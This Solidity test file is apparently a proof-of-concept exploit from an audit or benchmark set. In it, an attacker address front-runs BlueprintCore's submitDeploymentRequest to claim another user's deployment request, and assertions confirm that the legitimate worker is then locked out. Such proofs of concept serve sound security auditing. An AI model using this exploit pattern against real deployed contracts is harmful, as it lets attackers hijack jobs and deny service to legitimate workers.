// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker1 = address(0xB0B1);
        address worker2 = address(0xB0B2);
        address attacker = address(0xBAD);
        _attacker(attacker);

        (bytes32 pidA, bytes32 reqA) = _createIssued(bytes32(uint256(1)), address(0xA1));
        (bytes32 pidB, bytes32 reqB) = _createIssued(bytes32(uint256(2)), address(0xA2));

        bytes memory dataA =
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pidA, reqA);
        vm.prank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker should pick up before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "attacker did not pick up");
        assertEq(w, attacker, "attacker not recorded as worker");

        bytes memory dataB =
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pidB, reqB);
        vm.prank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker blocked after attacker pickup");
    }

    function _createIssued(bytes32 pid, address user) private returns (bytes32, bytes32) {
        vm.prank(user);
        bytes32 req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
        return (pid, req);
    }
}
